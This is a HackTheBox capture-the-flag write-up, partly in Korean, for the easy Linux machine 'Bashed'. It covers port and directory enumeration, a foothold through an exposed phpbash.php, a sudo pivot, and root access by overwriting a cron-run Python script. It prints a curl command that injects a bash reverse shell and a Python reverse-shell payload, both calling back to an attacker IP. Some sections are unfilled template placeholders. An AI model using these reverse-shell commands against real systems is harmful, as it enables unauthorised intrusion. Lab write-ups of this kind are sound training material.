# Bashed


|                |                  |
| -------------- | ---------------- |
| **Platform**   | HackTheBox       |
| **Type**       | Machine          |
| **OS**         | Linux            |
| **Difficulty** | Easy             |
| **Release**    | 2026-11-28       |
| **Solved**     | 2026-11-29       |
| **Status**     | Retired          |
| **IP**         | `10.129.138.223` |




## TL;DR

&lt;공격 흐름을 한두 줄로 요약&gt;

```
Recon → Enumeration → FootHold → User → Privilege Escalation → root
```

---

## 1. Recon

### Port Scan

```bash
nmap -p- --min-rate 1000 -oA full 10.129.138.223
```

```
PORT   STATE SERVICE
80/tcp open  http
```



```
nmap -sV -sC -p 80 10.129.138.223
```

```bash
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Arrexel's Development Site
```


| Port | Service | Notes               |
| :---- | :------- | :------------------- |
| 80   | HTTP    | Apache httpd 2.4.18 |




## 2. Enumeration

### 80 port 서버 디렉토리 탐색

```bash
ffuf -u http://10.129.138.223/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -ac 302
```



```markdown
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.138.223/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

.htaccessdkfpxxbz       [Status: 301, Size: 317, Words: 20, Lines: 10, Duration: 199ms]
js                      [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 201ms]
css                     [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 204ms]
uploads                 [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 202ms]
dev                     [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 198ms]
php                     [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 197ms]
fonts                   [Status: 301, Size: 316, Words: 20, Lines: 10, Duration: 197ms]
:: Progress: [29999/29999] :: Job [1/1] :: 201 req/sec :: Duration: [0:02:32] :: Errors: 1 ::
```



## 3. Foothold

### Vulnerability

phpbash.php 파일을 이용한 원격 접속

### Exploitation

```bash
# 공격자 서버
nc -lvnp 4444
```



```bash
# 해킹 대상 서버
curl -X POST http://10.129.139.127/dev/phpbash.php   --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.14.86/4444 0>&1'"
```

phpbash.php 파일이 /dev/phpbash.php라는 경로에 존재하며 해당 경로로 POST 요청을 보내서 원격 접속이 가능하다는것을 알수 있었습니다. 따라서 이를 이용해서 netcat으로 공격자 terminal을 통해서 접속 시도를 해보겠습니다.



## 4. User

```bash
sudo -l

Matching Defaults entries for www-data on bashed:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on bashed:
    (scriptmanager : scriptmanager) NOPASSWD: ALL
```

다음 결과상 script manager라는 계정이 아무 패스워드 없이 접근이 가능하다는 사실을 알 수 있었습니다.



```bash
sudo -u scriptmanager /bin/bash
id
uid=1001(scriptmanager) gid=1001(scriptmanager) groups=1001(scriptmanager)
```



## 5. Privilege Escalation

### Enumeration

```bash
ls -al /scripts
total 16
drwxrwxr--  2 scriptmanager scriptmanager 4096 Jun  2  2022 .
drwxr-xr-x 23 root          root          4096 Jun  2  2022 ..
-rw-r--r--  1 scriptmanager scriptmanager   58 Dec  4  2017 test.py
-rw-r--r--  1 root          root            12 Nov 28 22:13 test.txt
```

scriptmanager로 test.py라는 계정의 쓰기 권한이 존재하는 것을 알수 있습니다.

이를 이용해서 권한 상승을 노려보겠습니다.



### Exploitation

```bash
cat > /scripts/test.py << 'EOF'
import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.14.86",5555))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
EOF
```

다음과 같이 코드를 수정하고 nc를 이용해서 5555 포트를 활성화 하겠습니다

```bash
nc -lvnp 5555
```



1분이 지나면 해당 netcat으로 root 계정으로 접속한 것을 확인할 수 있습니다.

## Credentials


| User          | Password / Hash | Source          |
| :------------- | :--------------- | :--------------- |
| www-data      | NONE            | default account |
| scriptmanager | NOT PASSWORD    | sudo -l         |
| root          | NONE            | test.py         |


## Lessons Learned

- 리눅스 권한상승 3대 정찰 명령
  - sudo -l  : 내가 다른 계정으로 뭘 실행할 수 있는가?
  - cat /etc/passwd : 어떤 계정들이 있나?
  - find / -perm -4000 2&gt;/dev/null : SUID 바이너리 (권한 상승 후보)
- 

## References

- phpbash.php : 